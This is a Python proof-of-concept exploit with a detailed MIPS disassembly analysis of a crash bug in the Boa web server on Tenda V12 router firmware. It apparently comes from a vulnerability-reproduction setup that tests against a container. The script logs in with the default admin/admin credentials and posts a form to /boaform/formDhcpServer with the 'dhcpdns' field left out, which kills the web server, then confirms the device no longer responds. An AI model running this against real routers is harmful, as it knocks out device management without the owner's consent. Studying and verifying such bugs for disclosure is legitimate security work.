#!/usr/bin/env python3
"""VULN-v12-sweep1-formdhcpd-dhcpdns -- Tenda V12 V56.1.1.11 /boaform/formDhcpServer
missing `dhcpdns` parameter -> write to the immutable boaGetVar default string -> Boa crash.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formDhcpd @ 0x473300 (registered by boaFormDefine as formDhcpServer,
           URL /boaform/formDhcpServer)

Root cause (static, from work/rootfs/bin/boa):
  boaGetVar(req, name, default) is a thin wrapper over getcgiparam_multipart(): when the
  named field is absent it returns the `default` pointer unchanged:

      0x422fbc  lw  $t8, 0x24($fp)    ; rc of getcgiparam_multipart
      0x422fc0  bgez $t8, 0x422fd4    ; present -> allocate temp buffer
      0x422fc8  lw  $t8, 0xe0($fp)    ; absent  -> return a2 (the default)
      0x422fcc  b   0x423054
      0x423054  move $v0, $t8

  formDhcpd calls boaGetVar(req, "dhcpdns", "") and then modifies the returned buffer in
  place ("digit -> binary" conversion of the first byte) without checking whether the
  pointer is the read-only default:

      0x473e20  jalr  boaGetVar          ; boaGetVar(req, "dhcpdns", "")
      0x473e34  sw    $v0, 0x4c($fp)
      0x473e38  lw    $t8, 0x4c($fp)
      0x473e3c  lb    $t8, ($t8)          ; first byte of the value
      0x473e44  addiu $t8, $t8, -0x30     ; '0'..'9' -> 0..9
      0x473e50  lw    $t8, 0x4c($fp)
      0x473e54  sb    $v0, ($t8)          ; <-- write back into the returned buffer

  `a2` for every boaGetVar call in this handler is the empty-string literal at 0x4e0ba8,
  which lives in Boa's read-only first PT_LOAD (mapped r--p 0x408000-0x514000).  When
  `dhcpdns` is absent, 0x473e54 is a store to that read-only page -> SIGSEGV.

  Execution trace of the crash path (qemu-mips-static -d exec,nochain) confirms the
  SIGSEGV lands inside the basic block that starts at 0x473e30 (the return point of the
  boaGetVar call) and the very next block is Boa's SIGSEGV handler sigsegv @ 0x41da1c
  (syslog -> dump_request -> unlink("/var/run/boa.pid") -> abort()).

  Gate to reach the fault (all data-independent, supplied in the same POST):
      dhcpdenable=2            -> 0x4734dc bne $v0,2 -> 0x474268   (only ==2 continues)
      dhcpSubnetMask=255.255.255.0 -> inet_aton @ 0x4738a8 must succeed
      dhcpdns absent           -> boaGetVar returns the rodata default

  Control: adding `dhcpdns=1` makes boaGetVar return a freshly malloc'ed temp buffer
  (addTempStr @ 0x423044), the in-place sb is harmless, and the handler answers with its
  error page (dns1 inet_aton fails) while Boa stays alive.

Observed behaviour on this image (fresh container each run):
  dhcpdenable=2 & dhcpSubnetMask=255.255.255.0 & dhcpdns=1  -> HTTP 200, Boa alive
  dhcpdenable=2 & dhcpSubnetMask=255.255.255.0 (no dhcpdns) -> POST reset, Boa dead
  after the trigger, GET /admin/login.asp gets no response (connection refused/reset)

Prerequisites: admin session (Boa remembers the auth by source IP, no cookie) with the
default credentials admin/admin.

Usage:
    python3 poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py --target http://127.0.0.1:56879
    python3 poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py --target 127.0.0.1 --port 56879

The container must be freshly started (or restarted): the trigger kills Boa and the image
supervisor does not bring it back.  Every request carries the X-Repro-Nonce header (from
$REPRO_NONCE) so the captured pcap is bound to this verification run.
"""

import argparse
import json
import os
import socket
import sys
import time
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"

PATH = "/boaform/formDhcpServer"
# gates required by formDhcpd to reach the dhcpdns boaGetVar call
GATE = {"dhcpdenable": "2", "dhcpSubnetMask": "255.255.255.0"}
SUBMIT_URL = "/dhcp.asp"


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {
        "Host": "%s:%s" % (host, port),
        "Connection": "close",
    }
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    # --- 0. baseline: the service answers the login page -------------------
    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # --- 1. admin session (Boa tracks authorisation by client IP) ----------
    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # --- 2. control: same gates + dhcpdns present -> Boa survives ---------
    fields = dict(GATE)
    fields["dhcpdns"] = "1"
    fields["submit-url"] = SUBMIT_URL
    r, err = post_form(host, port, PATH, fields)
    st = r.status if r is not None else 0
    ok_control = (r is not None and st in (200, 301, 302) and is_alive(host, port))
    checks.add("对照：dhcpdenable=2 & dhcpSubnetMask=255.255.255.0 & dhcpdns=1 → "
               "HTTP %s 且 Boa 存活" % st,
               ok_control, "HTTP %s location=%s body=%r %s"
               % (st, r.location if r else "", r.text(80) if r else "", err or ""))

    # --- 3. trigger: dhcpdns absent -> boaGetVar returns the rodata default,
    #        handler writes to it (sb @0x473e54) -> SIGSEGV -> Boa dies -------
    fields = dict(GATE)
    fields["submit-url"] = SUBMIT_URL
    r, err = post_form(host, port, PATH, fields)
    st = r.status if r is not None else 0
    dead = False
    probe = []
    for _ in range(3):
        if not is_alive(host, port, timeout=1.5):
            dead = True
            probe.append("connect-failed")
            break
        probe.append("alive")
        time.sleep(0.5)
    checks.add("触发：dhcpdns 缺失 → boaGetVar 返回 .rodata 默认空串，"
               "sb@0x473e54 写只读页 → Boa 进程死亡",
               dead, "trigger HTTP %s err=%s probes=%s" % (st, err or "", ",".join(probe)))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formDhcpd dhcpdns: boaGetVar@0x473e20 missing field -> returns a2 default "
        "empty-string @0x4e0ba8 (.rodata, mapped r--p); in-place sb@0x473e54 -> SIGSEGV "
        "(qemu exec trace: block 0x473e30 -> sigsegv@0x41da1c); gate dhcpdenable=2 & "
        "dhcpSubnetMask=255.255.255.0; control with dhcpdns=1 -> HTTP 200 alive; "
        "trigger without dhcpdns -> POST reset, subsequent GET /admin/login.asp connect-failed"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formDhcpd-dhcpdns crash check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
